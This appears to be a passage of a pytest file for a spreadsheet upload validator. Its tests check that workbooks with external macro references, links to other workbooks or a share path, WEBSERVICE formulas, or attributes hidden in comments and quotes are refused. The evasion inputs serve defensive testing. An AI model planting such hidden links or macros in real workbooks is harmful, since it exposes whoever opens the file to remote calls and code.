    assert "not plain text" in _rejected(_package([(_VML, _control(fmla))]))


def _vml_shape(attributes: str) -> tuple[str, bytes]:
    return _VML, f"<xml><v:shape {attributes}><v:fill color=red/></v:shape></xml>".encode()


@pytest.mark.parametrize(
    "attributes",
    ['macro="[0]!Button1_Click"', "o:macro=Module1.DoIt", 'textlink="$B$2"', "linkedCell=$A$1"],
)
def test_vml_shape_attributes_of_the_workbook_itself_are_accepted(attributes: str) -> None:
    _decode(_package([_vml_shape(attributes)]))


@pytest.mark.parametrize(
    ("attributes", "message"),
    [
        (r"macro='C:\x\[ext.xlsm]S'!Run", "only macros in the workbook"),
        ("FMLAMACRO=PERSONAL.XLSB!Run", "only macros in the workbook"),
        ('textlink="[1]Sheet1!$A$1"', "other workbooks"),
        ("x:linkedCell=[1]Sheet1!$A$1", "other workbooks"),
        (f'listFillRange="{_QUOTED}"', "not allowed"),
    ],
)
def test_vml_shape_attributes_that_reach_outside_are_refused(attributes: str, message: str) -> None:
    assert message in _rejected(_package([_vml_shape(attributes)]))


@pytest.mark.parametrize(
    "attributes",
    [
        'alt="1 > 0" ',
        "title='1 > 0' ",
        'alt="a>b" o:spt="1" ',
        "alt=1<2 ",
        "title=Bob's ",
        'alt="1 > 0"',
    ],
)
@pytest.mark.parametrize(
    ("attribute", "message"),
    [
        (r"macro='C:\x\[ext.xlsm]S'!Run", "only macros in the workbook"),
        ('fmlaMacro="PERSONAL.XLSB!Run"', "only macros in the workbook"),
        ('textlink="[1]Sheet1!$A$1"', "other workbooks"),
        ('linkedCell="[1]Sheet1!$A$1"', "other workbooks"),
        ("listFillRange='[1]Sheet1!$A$1'", "other workbooks"),
    ],
)
def test_vml_shape_attributes_are_found_whatever_comes_before_them(
    attributes: str, attribute: str, message: str
) -> None:
    assert message in _rejected(_package([_vml_shape(attributes + attribute)]))


@pytest.mark.parametrize(
    ("attribute", "message"),
    [
        (r"""macro="C:\x\[ext.xlsm]S'!Run""", "only macros in the workbook"),
        (r"macro=Run'C:\x\[ext.xlsm]S'!Run", "only macros in the workbook"),
        ('textlink="[1]Sheet1!$A$1', "is not valid"),
    ],
)
def test_vml_shape_attributes_with_stray_quotes_are_read_to_their_end(
    attribute: str, message: str
) -> None:
    assert message in _rejected(_package([(_VML, f"<xml><v:shape {attribute}></xml>".encode())]))


def test_a_vml_link_with_an_unclosed_quote_is_removed() -> None:
    vml = f'<xml><v:shape href="{_SHARE}><v:fill/></xml>'
    archive, removed = _upload([(_VML, vml.encode())])
    assert [link.target for link in removed] == [f'"{_SHARE}']
    assert "host" not in archive.read(_VML).decode()


_HIDDEN_LINK = f"<v:shape href='{_SHARE}'/>"
_HIDDEN_MACRO = "<v:shape macro='PERSONAL.XLSB!Run' linkedCell='[1]Sheet1!$A$1'/>"


@pytest.mark.parametrize(
    "shapes",
    [
        f'<!-- href="https://example.com/ -->{_HIDDEN_LINK}<!-- " -->',
        f'<!-- src="https://example.com/ -->{_HIDDEN_LINK}<!-- " -->',
        f"<v:shape alt='href=\"https://example.com/' src='{_SHARE}' title='\"'/>",
        f'<v:shape alt=x"href="https://example.com/ src={_SHARE} "/>',
        f'<v:shape alt="a href="https://example.com/src={_SHARE} "/>',
        f"<v:shape alt='href=\"https://example.com/'src={_SHARE} title='\"'/>",
        f'<v:shape alt="href=https://example.com/"src ={_SHARE}/>',
        f'<!-- textlink="&quot; -->{_HIDDEN_MACRO}<!-- &quot;" -->',
        f'<!-- linkedCell="&quot; -->{_HIDDEN_MACRO}<!-- &quot;" -->',
        "<v:shape alt='textlink=\"&quot;' macro='PERSONAL.XLSB!Run' title='&quot;\"'/>",
    ],
)
def test_vml_attributes_inside_the_value_of_another_are_refused(shapes: str) -> None:
    vml = f"<xml>{shapes}</xml>".encode()
    assert "inside the value of another attribute" in _rejected(_package([(_VML, vml)]))


def test_a_vml_link_with_a_source_in_its_query_is_accepted() -> None:
    vml = b'<xml><v:shape href="https://example.com/?href=a&amp;src=mail"/></xml>'
    archive, removed = _upload([(_VML, vml)])
    assert removed == []
    assert archive.read(_VML) == vml


def test_vml_with_many_links_run_together_is_checked_in_linear_time() -> None:
    vml = "<xml><v:shape " + 'src=a"' * 300_000 + "/></xml>"
    with pytest.raises(UnsafeFormulaError, match="inside the value of another attribute"):
        list(upload_vml.links(vml))


def test_content_types_are_read_first_however_their_name_is_cased() -> None:
    sheet = ("xl/worksheets/a.vml", f"<worksheet {MAIN}/>".encode())
    parts = {**_base(), **_declared("/xl/worksheets/a.vml")}
    types = parts.pop("[Content_Types].xml")
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        for name, content in [sheet, *parts.items(), ("[content_types].XML", types)]:
            archive.writestr(name, content)
    assert "declared as another kind of part" in _rejected(buffer.getvalue())


def test_text_in_a_vml_drawing_is_accepted_unless_it_reads_as_an_attribute() -> None:
    caption = b"<xml><v:textbox><div>Run the macro, then link cells</div></v:textbox></xml>"
    _decode(_package([(_VML, caption)]))
    # Nothing is read as tags, so text shaped like an attribute is refused on the safe side.
    attribute = b"<xml><v:textbox><div>macro=[1]!Run</div></v:textbox></xml>"
    assert "only macros in the workbook" in _rejected(_package([(_VML, attribute)]))


@pytest.mark.parametrize(
    "part",
    [
        (_VML, _control('<x:FmlaLink>0">[1]Sheet1!$A$1</x:FmlaLink>')),
        (_VML, _control("<x:FmlaRange>$A$1:</x:FmlaRange>")),
        _vml_shape('textlink="$A$1 +"'),
        ("xl/ctrlProps/ctrlProp1.xml", f'<formControlPr {_X14} fmlaLink="0&quot;"/>'.encode()),
    ],
)
def test_form_control_links_that_cannot_be_read_are_refused(part: tuple[str, bytes]) -> None:
    # Unlike PivotTable formulas, these are plain references Excel always writes readably.
    assert "is not valid" in _rejected(_package([part]))


_VML_TYPE = "application/vnd.openxmlformats-officedocument.vmlDrawing"


@pytest.mark.parametrize(
    "declaration",
    [
        f'<Override PartName="/xl/drawings/vmlDrawing1.xml" ContentType="{_VML_TYPE}"/>',
        f'<Default Extension="bin" ContentType="{_VML_TYPE}"/>',
        f'<Default Extension="bin" ContentType="{_VML_TYPE}; charset=utf-8"/>',
        f'<Override PartName="/xl/drawings/vmlDrawing1.xml#.vml" ContentType="{_VML_TYPE}"/>',
        f'<Override PartName="/xl/drawings/vmlDrawing1.xml?.vml" ContentType="{_VML_TYPE}"/>',
    ],
)
def test_a_legacy_drawing_not_named_vml_is_refused(declaration: str) -> None:
    types = _base()["[Content_Types].xml"].replace(b"</Types>", f"{declaration}</Types>".encode())
    content = _package(replace={"[Content_Types].xml": types})
    assert "not named .vml" in _rejected(content)


@pytest.mark.parametrize(
    "target",
    [
        "../drawings/vmlDrawing1.bin",
        "../drawings/vmlDrawing1.xml#.vml",
        "../drawings/vmlDrawing1.bin?drawing=.vml",
        "../drawings/vmlDrawing1.bin%23.vml",
        "../drawings/vmlDrawing1.%76ml",
        "../drawings/vmlDrawing1.vml ",
        "../drawings/vmlDrawing1.vml#x",
    ],
)
def test_a_relationship_to_a_legacy_drawing_not_named_vml_is_refused(target: str) -> None:
    kind = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/vmlDrawing"
    rels = _relationships_to(kind, target)
    content = _package([("xl/worksheets/_rels/sheet1.xml.rels", rels)])
    assert "not named .vml" in _rejected(content)


def _relationships_to(kind: str, target: str) -> bytes:
    rels = "http://schemas.openxmlformats.org/package/2006/relationships"
    link = f'<Relationship Id="rId1" Type="{kind}" Target="{target}"/>'
    return f'<Relationships xmlns="{rels}">{link}</Relationships>'.encode()


def test_a_workbook_with_comments_is_accepted() -> None:
    workbook = Workbook()
    sheet = workbook.active
    assert sheet is not None
    sheet["A1"].comment = Comment("note", "me")
    buffer = io.BytesIO()
    workbook.save(buffer)
    with zipfile.ZipFile(buffer) as archive:
        assert any(name.endswith(".vml") for name in archive.namelist())
    _decode(buffer.getvalue())


_XDR = 'xmlns:xdr="http://schemas.openxmlformats.org/drawingml/2006/spreadsheetDrawing"'


def _shape(attributes: str) -> tuple[str, bytes]:
    drawing = f"<xdr:wsDr {_XDR}><xdr:sp {attributes}/></xdr:wsDr>"
    return "xl/drawings/drawing1.xml", drawing.encode()


def _button(attributes: str) -> tuple[str, bytes]:
    control = f"<controls><control><controlPr {attributes}/></control></controls>"
    sheet = f"<worksheet {MAIN}>{control}</worksheet>"
    return "xl/worksheets/sheet9.xml", sheet.encode()


def _form_control(attributes: str) -> tuple[str, bytes]:
    return "xl/ctrlProps/ctrlProp1.xml", f"<formControlPr {_X14} {attributes}/>".encode()


_Part = Callable[[str], tuple[str, bytes]]


@pytest.mark.parametrize("part", [_shape, _button, _form_control])
@pytest.mark.parametrize("macro", ["", "Button1_Click", "[0]!Button1_Click", "Module1.DoIt"])
def test_macros_of_the_workbook_itself_are_accepted(part: _Part, macro: str) -> None:
    attribute = "fmlaMacro" if part is _form_control else "macro"
    _decode(_package([part(f'{attribute}="{macro}"')]))


@pytest.mark.parametrize("part", [_shape, _button, _form_control])
@pytest.mark.parametrize(
    "macro", [r"&apos;C:\x\[ext.xlsm]S&apos;!Run", "[1]!Run", "PERSONAL.XLSB!Run", "=Run()"]
)
def test_macros_elsewhere_are_refused(part: _Part, macro: str) -> None:
    attribute = "fmlaMacro" if part is _form_control else "macro"
    assert "only macros in the workbook" in _rejected(_package([part(f'{attribute}="{macro}"')]))


@pytest.mark.parametrize(
    "attributes",
    ['textlink="$B$2"', 'linkedCell="$A$1" listFillRange="Sheet!$B$1:$B$3"'],
)
def test_shape_and_control_cell_links_of_the_workbook_are_accepted(attributes: str) -> None:
    part = _shape if attributes.startswith("textlink") else _button
    _decode(_package([part(attributes)]))


@pytest.mark.parametrize(
    "part",
    [
        _shape(r'textlink="&apos;C:\x\[ext.xlsx]S&apos;!$A$1"'),
        _button('linkedCell="[1]Sheet1!$A$1"'),
        _button(f'listFillRange="{_QUOTED}"'),
    ],
)
def test_shape_and_control_cell_links_elsewhere_are_refused(part: tuple[str, bytes]) -> None:
    _rejected(_package([part]))


@pytest.mark.parametrize(
    "name",
    [
        "excel_controls.xlsx",
        "excel_shapes.xlsx",
        "excel_objects.xlsx",
        "excel_chartex.xlsx",
        "excel_sparklines.xlsx",
        "excel_slicers.xlsx",
        "excel_pivot_ext.xlsx",
        "excel_dynamic_arrays.xlsx",
    ],
)
def test_workbooks_saved_by_excel_are_accepted(name: str) -> None:
    content = (Path(__file__).parent / "fixtures" / name).read_bytes()
    assert _decode(content) == content


STRICT = "http://purl.oclc.org/ooxml/spreadsheetml/main"
SHEET_TYPE = "application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"


def _declared(part: str, kind: str = SHEET_TYPE) -> dict[str, bytes]:
    types = _base()["[Content_Types].xml"]
    override = f'<Override PartName="{part}" ContentType="{kind}"/></Types>'
    return {"[Content_Types].xml": types.replace(b"</Types>", override.encode())}


@pytest.mark.parametrize(
    "namespace", [STRICT, "http://purl.oclc.org/ooxml/drawingml/chart"], ids=["sheet", "chart"]
)
def test_formulas_are_found_in_strict_open_xml_parts(namespace: str) -> None:
    part = f'<root xmlns="{namespace}"><f>{ATTACK}</f></root>'.encode()
    assert "WEBSERVICE" in _rejected(_package([("xl/other.xml", part)]))


@pytest.mark.parametrize(
    "declared",
    ["/xl/w%6Frksheets/other.xml", "/xl/./worksheets/other.xml", "/XL/worksheets/OTHER.xml"],
)
def test_a_declared_type_applies_however_the_part_name_is_written(declared: str) -> None:
    part = ("xl/worksheets/other.xml", f"<root><f>{ATTACK}</f></root>".encode())
    assert "WEBSERVICE" in _rejected(_package([part], _declared(declared)))


def test_a_part_with_two_declared_types_is_refused() -> None:
    declared = _declared("/xl/worksheets/%73heet1.xml", "application/xml")
    assert "two content types" in _rejected(_package(replace=declared))


def test_a_worksheet_named_as_a_legacy_drawing_is_refused() -> None:
    sheet = ("xl/worksheets/a.vml", f"<worksheet {MAIN}><f>{ATTACK}</f></worksheet>".encode())
    message = _rejected(_package([sheet], _declared("/xl/worksheets/a.vml")))
    assert "named as a legacy drawing" in message


@pytest.mark.parametrize(
    "element",
    ["f", "definedName", "formula", "formula1", "calculatedColumnFormula", "totalsRowFormula"],
)
@pytest.mark.parametrize(
    "formula",
    [
        f"<x/>{ATTACK}",
        f"1+<x/>{ATTACK}",
        f"<x>1</x>{ATTACK}",
        f"<f>1</f>+{ATTACK}",
        f"<f>1</f><f/>+{ATTACK}",
        f"1+<f>{ATTACK}</f>",
        "WEB<x/>SERVICE(1)",
    ],
)
def test_formulas_with_elements_inside_are_refused(element: str, formula: str) -> None:
    part = f"<root {MAIN}><{element}>{formula}</{element}></root>".encode()
    assert "elements inside it" in _rejected(_package([("xl/other.xml", part)]))


def test_a_comment_does_not_hide_the_rest_of_a_formula() -> None:
    part = f"<root {MAIN}><f>1+<!-- -->{ATTACK}</f></root>".encode()
    assert "WEBSERVICE" in _rejected(_package([("xl/other.xml", part)]))


def test_a_formula_inside_an_extension_element_is_read() -> None:
    body = "<root {}><formula1> <f>{}</f> </formula1></root>"
    _decode(_package([("xl/other.xml", body.format(MAIN, "A1:A3").encode())]))
    assert "WEBSERVICE" in _rejected(
        _package([("xl/other.xml", body.format(MAIN, ATTACK).encode())])
    )


@pytest.mark.filterwarnings("ignore:File contains an invalid specification")
@pytest.mark.parametrize("large", [False, True])
async def test_a_strict_open_xml_workbook_is_refused_with_what_to_do(
    call_error: ToolCall, files: Path, monkeypatch: pytest.MonkeyPatch, large: bool
) -> None:
    if large:
        monkeypatch.setattr(lazy_edit, "LAZY_SHEET_BYTES", 0)
    strict = {
        name: content.replace(MAIN[7:-1].encode(), STRICT.encode()).replace(
            b"http://schemas.openxmlformats.org/officeDocument/2006/relationships",
            b"http://purl.oclc.org/ooxml/officeDocument/relationships",
        )
        for name, content in _base().items()
    }
    content = _package(replace=strict)
    (files / "strict.xlsx").write_bytes(content)
    encoded = base64.b64encode(content).decode()
    messages = [
        await call_error("describe_workbook", path="strict.xlsx"),
        await call_error("read_range", path="strict.xlsx", sheet="Sheet"),
        await call_error("write_range", path="strict.xlsx", sheet="Sheet", at="A1", rows=[[1]]),
        await call_error("import_workbook", path="new.xlsx", content_base64=encoded),
    ]
    assert all("Strict Open XML" in message for message in messages), messages
    assert (files / "strict.xlsx").read_bytes() == content


@pytest.mark.parametrize("encoding", ["unknown-charset", "shift_jis"])
def test_a_part_in_an_unreadable_encoding_is_refused(encoding: str) -> None:
    sheet = f'<?xml version="1.0" encoding="{encoding}"?><worksheet/>'.encode()
    for part in ("xl/worksheets/sheet9.xml", "xl/worksheets/sheet9.bin"):
        assert "encoding that cannot be read" in _rejected(_package([(part, sheet)]))
